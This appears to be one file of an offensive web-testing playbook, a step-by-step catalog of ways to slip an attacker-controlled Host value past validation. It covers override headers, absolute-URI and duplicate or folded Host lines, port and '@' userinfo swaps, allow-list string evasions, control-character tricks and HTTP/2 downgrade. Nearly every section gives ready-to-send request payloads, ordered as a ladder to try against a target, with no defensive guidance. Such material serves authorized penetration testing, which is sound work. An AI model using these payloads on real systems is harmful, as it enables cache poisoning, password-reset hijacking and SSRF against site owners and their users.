# Bypass Techniques (getting your value accepted)

How to smuggle an attacker-controlled host value past validation, allow-lists, and
front-end normalization. These are the **delivery** techniques (catalog §A) that you pair
with any sink in §B–§H. If raw `Host` is locked down, work *down* this file — the order is
roughly most- to least-likely-to-work. Foundation: PortSwigger *HTTP Host header attacks*
+ OWASP WSTG *Testing for Host Header Injection*; parser quirks overlap with
`../request-smuggling`.

> ⚑ The root cause you're exploiting is almost always a **validation-vs-use split**: one
> component checks the host, a *different* component uses it, and they disagree on which
> header / which duplicate / how to parse. Your job is to find a representation that the
> validator accepts (or ignores) but the consumer trusts.

---

## 1. The Host-override header matrix ★ (try in this order)

When `Host` is validated, the stack frequently still honors a forwarding header. Send a
valid `Host` and add one override at a time:

| # | Header | Example | Honored by (seen) |
|---|--------|---------|-------------------|
| 1 | `X-Forwarded-Host` ★★ | `X-Forwarded-Host: ‹YOUR-HOST›` | Symfony, Spring, many Express/Node, nginx-fronted |
| 2 | `Forwarded` (RFC 7239) | `Forwarded: host=‹YOUR-HOST›;proto=https` | newer frameworks/proxies |
| 3 | `X-Host` | `X-Host: ‹YOUR-HOST›` | some middleware/CDNs |
| 4 | `X-Forwarded-Server` | `X-Forwarded-Server: ‹YOUR-HOST›` | legacy proxy vhost selection |
| 5 | `X-HTTP-Host-Override` | `X-HTTP-Host-Override: ‹YOUR-HOST›` | some gateways/SDKs |
| 6 | `X-Original-Host` | `X-Original-Host: ‹YOUR-HOST›` | rewrite middleware |
| 7 | `X-Forwarded-Proto`/`-Scheme` | `X-Forwarded-Proto: http` | scheme flip in generated links |
| 8 | `:authority` (HTTP/2) | `:authority: ‹YOUR-HOST›` | HTTP/2 front-ends; desync on downgrade |

★ Don't test these one-session-each by hand — fire **Burp Param Miner → Guess headers**
to learn which the stack reflects/honors in one pass. Also try **multiple at once**
(`Host` + `X-Forwarded-Host` + `Forwarded`) since some stacks prefer different ones for
routing vs link-building.

Supply a **bare host** (`evil.test`), not a URL (`https://evil.test/`) — a common reason
the override "doesn't work."

## 2. Absolute-URI request line ★

Put a full URL in the request target. RFC 7230 says the server must ignore the `Host`
when an absolute form is present and reconstruct from the request target — but many
servers do the opposite or mix the two, and front-end vs back-end disagree:
```http
GET https://‹YOUR-HOST›/path HTTP/1.1
Host: ‹TARGET›
```
Keep a real `Host` so the front-end still routes to the target; the app's URL builder may
take the absolute URI. Also try `@`/port tricks inside the absolute URI:
```http
GET https://‹TARGET›@‹YOUR-HOST›/ HTTP/1.1
Host: ‹TARGET›
```

## 3. Duplicate / multiple Host headers

Front-end validates one, back-end/app uses the other:
```http
Host: ‹TARGET›
Host: ‹YOUR-HOST›
```
Try **both orderings**. Some stacks concatenate (`‹TARGET›, ‹YOUR-HOST›`) — then use the
comma/second value downstream. Pair with smuggling where the front-end forwards both but
the back-end reads the last (`../request-smuggling/03-techniques-catalog.md`).

## 4. Indented / line-folded Host (obsolete folding)

A leading space/tab on a second line is obsolete "line folding" (RFC 7230 deprecates it)
— parsers disagree, so one side may see a continuation of the first Host while the other
sees a separate value:
```http
Host: ‹TARGET›
 Host: ‹YOUR-HOST›
```
Also try a *single* folded Host whose continuation carries your host:
```http
Host: ‹TARGET›
	‹YOUR-HOST›
```
⚑ Many hardened servers reject folding outright — but when it's behind a lenient proxy,
it's a reliable validation-vs-use split.

## 5. Port injection

The hostname passes an allow-list but the port segment is attacker-controlled and gets
concatenated into links/decisions:
```http
Host: ‹TARGET›:‹YOUR-HOST›                 →  https://‹TARGET›:‹YOUR-HOST›/...
Host: ‹TARGET›:0/‹YOUR-HOST›
```
Also use the port to inject non-numeric junk that breaks a downstream parser into treating
your value as the host, or to carry a payload (`Host: ‹TARGET›:80</script>...`).

## 6. Userinfo (`@`) authority swap ★

Everything before `@` is userinfo; the real authority is after it. Pass the allow-list on
the hostname while making the *effective* host yours:
```http
Host: ‹TARGET›@‹YOUR-HOST›          Host: ‹TARGET›:443@‹YOUR-HOST›
```
Especially effective against link generators whose output a browser/mail client re-parses
(`user@host` → authority = `‹YOUR-HOST›`).

## 7. Supplied-via-parameter

Some apps read the "host" from a query/body/JSON field, a cookie, or a templating var
rather than the header — poison *that*:
```
?host=‹YOUR-HOST›      ?domain=      ?r=      {"host":"‹YOUR-HOST›"}      Cookie: host=‹YOUR-HOST›
```
Grep JS/source for `host`, `domain`, `baseUrl`, `siteUrl`, `SERVER_NAME` reads.

## 8. Allow-list / validation evasion for the hostname itself

When there *is* a host allow-list, borrow the open-redirect bypass arsenal
(`../open-redirect/04-bypass-techniques.md`) — the string parsing is the same:
```
evil.‹TARGET›            (prefix/suffix confusion if it checks "contains ‹TARGET›")
‹TARGET›.evil.test       (checks "startswith ‹TARGET›")
‹TARGET›evil.test        (missing dot boundary)
‹YOUR-HOST›#.‹TARGET›    ‹YOUR-HOST›?.‹TARGET›     ‹YOUR-HOST›\.‹TARGET›
‹TARGET›%2e evil.test    (encoded dot)             xn--…         (punycode/IDN)
‹TARGET›。evil.test       (ideographic full stop → normalizes to .)
trailing dot: ‹YOUR-HOST›.      case: ‹YOUR-HOST› vs ‹Your-Host›
```
⚑ These dodge *string* checks on the host value; they do **not** help if the host must
resolve/route — for routing SSRF you need a host the proxy will actually connect to.

## 9. Encoding, whitespace & control-char tricks

- Tab/space padding around the value: `Host:‹YOUR-HOST›` vs `Host: ‹YOUR-HOST›`.
- Trailing CR/LF or NUL that a lenient parser trims but a validator trips on.
- Mixed case (`hOsT:`) — header-name casing is case-insensitive but some naive filters
  key on exact `Host`.
- Unicode/overlong that normalizes to the allowed host on one side only.
- ⚑ True CRLF *injection* into the Host (newline → inject a whole second header or split
  the request) overlaps with response splitting / smuggling — see
  `../request-smuggling` and don't confuse it with simple Host override.

## 10. HTTP/2 & downgrade

Set `:authority` to your host and leave a benign `Host`, or vice-versa; on HTTP/2→1
downgrade the front-end and back-end can disagree about which becomes the `Host`
(`../request-smuggling/04-http2-and-downgrade.md`). Also a route to re-exploit
first-request routing where HTTP/1 was patched.

---

## Fast ladder

1. Plain `Host`. 2. `X-Forwarded-Host` (★ start here if `Host` is validated).
3. `Forwarded`/`X-Host`/`X-Forwarded-Server`/`X-HTTP-Host-Override`/`X-Original-Host`
   (Param Miner the lot). 4. Absolute-URI request line. 5. Duplicate / indented / folded
   Host. 6. Port / `@` userinfo. 7. Supplied-via-param. 8. Allow-list string evasion.
9. HTTP/2 `:authority` + downgrade.

**Sinks to deliver into:** `03` catalog §B–§H. **Automation:** `09`.
